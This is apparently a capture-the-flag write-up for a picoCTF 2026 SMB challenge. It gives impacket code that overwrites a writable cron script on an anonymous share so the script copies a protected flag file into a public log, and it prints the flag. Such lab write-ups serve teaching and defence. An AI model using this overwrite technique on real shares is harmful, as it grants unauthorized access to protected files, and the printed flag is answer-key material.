# Printer Shares 3

## Overview

This is a **Hard General Skills** challenge from **picoCTF 2026**, made by *Janice He*.

The description says: "I accidentally left the debug script in place… Well, I think that's fine - No one could possibly access my super secure directory"

The public SMB share contains a debug script that is run periodically by a cron job.

## Goal

Use the writable debug script to read the protected flag from a directory that the SMB user cannot access directly.

## Tools Used

| Tool | What it does |
| --- | --- |
| `smbclient` or Python + `impacket` | Reads and writes files on the public SMB share. |
| Shell scripting | Makes the cron job print the flag into a readable log file. |

## Important Concepts

- **Command injection via a script:** if a script runs with higher privileges and is writable by a lower-privileged user, that user can change what it executes.
- **Cron job:** a scheduled task. Here the script runs every minute.
- **Privilege boundary:** the cron job can read `/challenge/secure-shares/flag.txt` even though the SMB user cannot.

## Step-by-Step Explanation

![The Printer Shares 3 challenge page](images/challenge-overview.png)

### 1. Inspect the public share

Launch the instance and check the SMB port (for example `xebec.cylabacademy.net:29112`).

List the public share:

```python
from impacket.smbconnection import SMBConnection
import io

c = SMBConnection('xebec.cylabacademy.net', 'xebec.cylabacademy.net', sess_port=29112, timeout=10)
c.login('', '')

for f in c.listPath('shares', '*'):
    name = f.get_longname()
    print(name, f.get_filesize())
    if name not in ('.', '..'):
        buf = io.BytesIO()
        c.getFile('shares', name, buf.write)
        print(buf.getvalue())
c.logoff()
```

The public share contains `script.sh`:

```bash
#!/bin/bash
# this script runs every minute
echo "Health Check: $(date)"
```

### 2. Replace `script.sh` with one that reads the flag

The script is writable and is executed every minute. Add a command that reads the protected flag and writes it to `cron.log` in the same public share:

```bash
#!/bin/bash
# this script runs every minute
echo "Health Check: $(date)"
echo "FLAG: $(cat /challenge/secure-shares/flag.txt 2>/dev/null)"
```

Upload it with `impacket`:

```python
from impacket.smbconnection import SMBConnection
import io

content = b'''#!/bin/bash
# this script runs every minute
echo "Health Check: $(date)"
echo "FLAG: $(cat /challenge/secure-shares/flag.txt 2>/dev/null)"
'''

c = SMBConnection('xebec.cylabacademy.net', 'xebec.cylabacademy.net', sess_port=29112, timeout=10)
c.login('', '')
buf = io.BytesIO(content)
c.putFile('shares', 'script.sh', buf.read)
c.logoff()
```

### 3. Wait for cron and read `cron.log`

Wait about one minute, then download `cron.log` from the public share again:

```python
from impacket.smbconnection import SMBConnection
import io

c = SMBConnection('xebec.cylabacademy.net', 'xebec.cylabacademy.net', sess_port=29112, timeout=10)
c.login('', '')
buf = io.BytesIO()
c.getFile('shares', 'cron.log', buf.write)
print(buf.getvalue().decode())
c.logoff()
```

The log now contains the flag line.

## Result

```text
academy{5mb_pr1nter_5h4re5_r3v3r53_7fd8082c}
```

## What We Learned

- Never let low-privileged users write scripts that run as a higher-privileged user or cron job.
- A "super secure directory" does not help if a privileged script can be changed to read it.
- Logs in public shares can leak output from privileged scripts.
